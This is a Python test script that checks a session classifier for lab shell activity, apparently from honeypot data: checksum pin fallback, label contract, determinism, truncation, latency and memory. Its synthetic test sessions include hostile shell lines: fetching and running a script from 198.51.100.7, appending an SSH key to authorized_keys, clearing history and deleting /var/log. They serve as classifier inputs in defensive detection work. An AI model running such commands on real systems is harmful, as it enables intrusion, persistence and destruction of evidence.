"""TEST-free engineering checks of the prefix candidate for the D-081 adoption list (hybrid plan, D-422).

No dataset, annotation or TEST file is read. Inputs: synthetic sessions written here, and the command text of live
lab sessions from the lab database (read-only). Checks, through the production loader and the Phase 9 router:

1. loads strictly, the SHA-256 pin is enforced (a wrong pin falls back to the rules, never raises);
2. the output contract: 7 labels in alphabetical order, sigmoid scores in [0, 1], global threshold 0.5;
3. determinism: the same text gives byte-identical scores on repeat calls;
4. head truncation at 128 tokens (a long session is marked truncated);
5. single-call CPU latency on this VM (p50/p95/max) against the D-067 2,000 ms timeout;
6. peak resident memory of the process against the 1,536 MiB container limit.

    .venv-ml/bin/python scripts/hybrid/prefix_model_checks.py --db PATH [--n 300] [--out docs/phases/evidence/...]
"""
from __future__ import annotations

import argparse
import json
import resource
import sqlite3
import statistics
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from ai_core.classifier.contract import LABELS  # noqa: E402
from ai_core.classifier.loader import ClassifierConfig, SessionClassifier  # noqa: E402
from ai_core.classifier.result import ClassificationMetadata  # noqa: E402
from ai_core.classifier.router import ClassifierRouter  # noqa: E402
from ai_core.sessions.fullsession import build_full_session  # noqa: E402

PREFIX = "PREFIX_checkpoint.pth"
PREFIX_SHA256 = "708946fa589bc5fe0e87ce16086225b680e8264cf06c884941e93350e43544b3"   # D-081, D-421
CONTAINER_LIMIT_MIB, TIMEOUT_MS = 1536, 2000.0
SYNTHETIC = (["uname -a"], ["cat /proc/cpuinfo", "free -m", "w"],
             ["wget http://198.51.100.7/a.sh", "chmod +x a.sh", "./a.sh"],
             ["echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", "crontab -l"], ["history -c", "rm -rf /var/log/*"])


def lab_texts(db: Path, n: int) -> list:
    c = sqlite3.connect(f"file:{db}?mode=ro", uri=True)
    sids = [r[0] for r in c.execute("SELECT session_id FROM sessions WHERE command_count > 0 ORDER BY session_id")][:n]
    out = []
    for sid in sids:
        cmds = [r[0] for r in c.execute("SELECT command_text FROM commands WHERE session_id=? AND is_empty=0 ORDER BY "
                                        "timestamp_us, file_seq, byte_offset_start", (sid,))]
        t = build_full_session(cmds)
        if t.strip():
            out.append(t)
    return out


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--db", type=Path, required=True)
    ap.add_argument("--n", type=int, default=300)
    ap.add_argument("--out", type=Path, default=ROOT / "docs/phases/evidence/hybrid_prefix_model_checks.json")
    a = ap.parse_args(argv)
    md = ROOT / "models/models"
    cfg = ClassifierConfig(model_dir=md, checkpoint_name=PREFIX, expected_sha256=PREFIX_SHA256)
    res = {"generated": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"), "decision": "D-422",
           "checkpoint": PREFIX, "sha256": PREFIX_SHA256, "inputs": "synthetic sessions + live lab command text; no "
           "dataset, annotation or TEST file"}

    # 1. pin enforced at the router level: a wrong pin gives the rule fallback, never an exception
    bad = ClassifierRouter(model_config=ClassifierConfig(model_dir=md, checkpoint_name=PREFIX, expected_sha256="0" * 64))
    r_bad = bad.classify("s-bad", "uname -a", ClassificationMetadata(command_count_total=1,
                                                                    full_session_rule="section0-v1")).to_dict()
    t0 = time.perf_counter()
    clf = SessionClassifier.load(cfg)
    load_s = time.perf_counter() - t0
    router = ClassifierRouter(model_config=cfg)
    r_ok = router.classify("s-ok", "uname -a", ClassificationMetadata(command_count_total=1,
                                                                     full_session_rule="section0-v1")).to_dict()
    res["load"] = {"seconds": round(load_s, 2), "model_version": clf.model_version,
                   "router_method_with_correct_pin": r_ok["method"], "router_status": r_ok["status"],
                   "router_method_with_wrong_pin": r_bad["method"], "wrong_pin_fallback_reason": r_bad["fallback_reason"]}

    # 2./3. contract and determinism
    texts = [build_full_session(s) for s in SYNTHETIC] + lab_texts(a.db, a.n)
    p1 = [clf.predict(t) for t in texts[:40]]
    p2 = [clf.predict(t) for t in texts[:40]]
    res["contract"] = {
        "labels_alphabetical": list(LABELS) == sorted(LABELS) and all(list(p.scores) == list(LABELS) for p in p1),
        "scores_in_unit_interval": all(0.0 <= v <= 1.0 for p in p1 for v in p.scores.values()),
        "threshold": p1[0].threshold,
        "labels_follow_threshold": all(set(p.predicted_labels) == {k for k, v in p.scores.items() if v >= p.threshold}
                                       for p in p1),
        "deterministic_repeat": all(x.scores == y.scores for x, y in zip(p1, p2))}
    long_text = build_full_session(["cat /proc/cpuinfo"] * 200)
    pl = clf.predict(long_text)
    res["truncation"] = {"long_session_tokens_fed": pl.token_count, "truncated": pl.truncated}
    res["synthetic_examples"] = [{"commands": len(s), "labels": list(clf.predict(build_full_session(s)).predicted_labels)}
                                 for s in SYNTHETIC]

    # 5. single-call latency (the live path classifies one session per call)
    lat = []
    for t in texts:
        s = time.perf_counter()
        clf.predict(t)
        lat.append((time.perf_counter() - s) * 1000)
    lat.sort()
    res["latency_ms_single_call"] = {"n": len(lat), "p50": round(statistics.median(lat), 1),
                                     "p95": round(lat[int(0.95 * (len(lat) - 1))], 1), "max": round(lat[-1], 1),
                                     "timeout_ms": TIMEOUT_MS, "within_timeout": lat[-1] < TIMEOUT_MS}
    # 6. memory (ru_maxrss is KiB on Linux)
    peak = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss / 1024
    res["memory"] = {"peak_rss_mib": round(peak, 1), "container_limit_mib": CONTAINER_LIMIT_MIB,
                     "note": "this process holds two loaded copies (loader + router), so the live single copy is lower",
                     "within_limit": peak < CONTAINER_LIMIT_MIB}
    res["all_ok"] = (r_ok["method"] == "distilbert" and r_bad["method"] == "rule_fallback"
                     and all(res["contract"][k] for k in ("labels_alphabetical", "scores_in_unit_interval",
                                                           "labels_follow_threshold", "deterministic_repeat"))
                     and res["truncation"]["truncated"] and res["latency_ms_single_call"]["within_timeout"]
                     and res["memory"]["within_limit"])
    a.out.write_text(json.dumps(res, indent=1, sort_keys=True) + "\n")
    print(json.dumps(res, indent=1, sort_keys=True))
    return 0 if res["all_ok"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
